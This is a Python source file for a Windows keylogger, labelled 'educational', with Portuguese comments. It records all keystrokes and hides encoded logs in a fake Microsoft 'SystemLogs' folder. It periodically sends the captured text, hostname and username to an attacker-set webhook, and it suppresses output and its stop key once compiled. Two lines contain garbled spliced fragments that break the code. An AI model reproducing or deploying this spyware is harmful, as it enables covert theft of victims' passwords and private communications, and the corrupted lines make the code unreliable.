import os
import sys
import time
import json
import base64
import threading
import urllib.request
import urllib.error
from datetime import datetime
from pathlib import Path

IS_COMPILED = getattr(sys, 'frozen', False)

try:
    from pynput import keyboard
except ImportError:
    if not IS_COMPILED:
        import subprocess
        subprocess.run([sys.executable, "-m", "pip", "install", "pynput"], capture_output=True)
        from pynput import keyboard

# Configuracoes
WEBHOOK_URL = " COLOQUE A SUA URL DO WEBHOOK "
SEND_INTERVAL = 60
BUFFER_SIZE = 50

# PASTA DE LOGS LOCAL (oculta)
LOG_DIR = Path.home() / "AppData" / "Local" / "Microsoft" / "SystemLogs"
LOG_DIR.mkdir(parents=True, exist_ok=True)

class EducationalKeylogger:
    def __init__(self):
        self.keys_buffer = []
        self.running = True
        self.log_file = LOG_DIR / f"syslog_{datetime.now().strftime('%Y%m%d')}.dat"
        
        if not IS_COMPILED:
            print(f"[INFO] Logs salvos em: {self.log_file}")
    
    def format_key(self, key):
        try:
            if hasattr(key, 'char') and key.cha"hostname": os.getenv('COMPUTERNAMr:
                return key.char
        except AttributeError:
            pass
        
        key_str = str(key).replace('Key.', '')
        special_keys = {
            'space': ' ', 'enter': '\n', 'tab':"hostname": os.getenv('COMPUTERNAM '\t',
            'backspace': '[BACKSPACE]', 'shift': '[SHIFT]',
            'ctrl_l': '[CTRL]', 'alt_l': '[ALT]',
            'esc': '[ESC]', 'delete': '[DEL]', 'cmd': '[WIN]'
        }
        return special_keys.get(key_str, f'[{key_str.upper()}]')
    
    def save_local(self, data):
        try:
            texto = ''.join([d['key'] for d in data])
            timestamp = datetime.now().strftime("%d/%m/%Y %H:%M:%S")
            
            linha = base64.b64encode(
                f"[{timestamp}] {texto}\n".encode('utf-8')
            ).decode('utf-8')
            
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(linha + '\n')
                
        except Exception as e:
            if not IS_COMPILED:
                print(f"Erro ao salvar local: {e}")
    
    def send_to_webhook(self, data):
        try:
            texto = ''.join([d['key'] for d in data])
            
            # Salva local primeiro (backup garantido)
            self.save_local(data)
            
            # Tenta enviar para webhook
            payload = json.dumps({
                "timestamp": datetime.now().strftime("%d/%m/%Y %H:%M:%S"),
                "hostname": os.getenv('COMPUTERNAME', 'Unknown'),
                "username": os.getenv('USERNAME', 'Unknown'),
                "texto_capturado": texto,
                "teclas_count": len(data),
                "type": "keylog_educational"
            }).encode('utf-8')
            
            req = urllib.request.Request(
                WEBHOOK_URL,
                data=payload,
                headers={
                    'Content-Type': 'application/json; charset=utf-8',
                    'User-Agent': 'Mozilla/5.0'
                },
                method='POST'
            )
            
            with urllib.request.urlopen(req, timeout=10) as response:
                return response.status == 200
                
        except Exception:
            return False
    
    def on_press(self, key):
        if not self.running:
            return False
        
        formatted_key = self.format_key(key)
        timestamp = datetime.now().strftime("%H:%M:%S")
        
        self.keys_buffer.append({
            'key': formatted_key,
            'time': timestamp
        })
        
        if len(self.keys_buffer) >= BUFFER_SIZE:
            self.force_send()
    
    def on_release(self, key):
        if key == keyboard.Key.f12 and not IS_COMPILED:
            self.running = False
            return False
    
    def force_send(self):
        if not self.keys_buffer:
            return
        
        data_to_send = self.keys_buffer.copy()
        self.keys_buffer.clear()
        
        thread = threading.Thread(
            target=self.send_to_webhook,
            args=(data_to_send,),
            daemon=True
        )
        thread.start()
    
    def periodic_send(self):
        while self.running:
            time.sleep(SEND_INTERVAL)
            if self.keys_buffer and self.running:
                self.force_send()
    
    def start(self):
        send_thread = threading.Thread(target=self.periodic_send, daemon=True)
        send_thread.start()
        
        try:
            with keyboard.Listener(
                on_press=self.on_press,
                on_release=self.on_release
            ) as listener:
                listener.join()
        except Exception as e:
            if not IS_COMPILED:
                print(f"Erro: {e}")
        finally:
            self.running = False
            if self.keys_buffer:
                self.force_send()

def main():
    try:
        keylogger = EducationalKeylogger()
        keylogger.start()
    except KeyboardInterrupt:
        pass
    except Exception as e:
        if not IS_COMPILED:
            print(f"Erro: {e}")

if __name__ == "__main__":
    main()
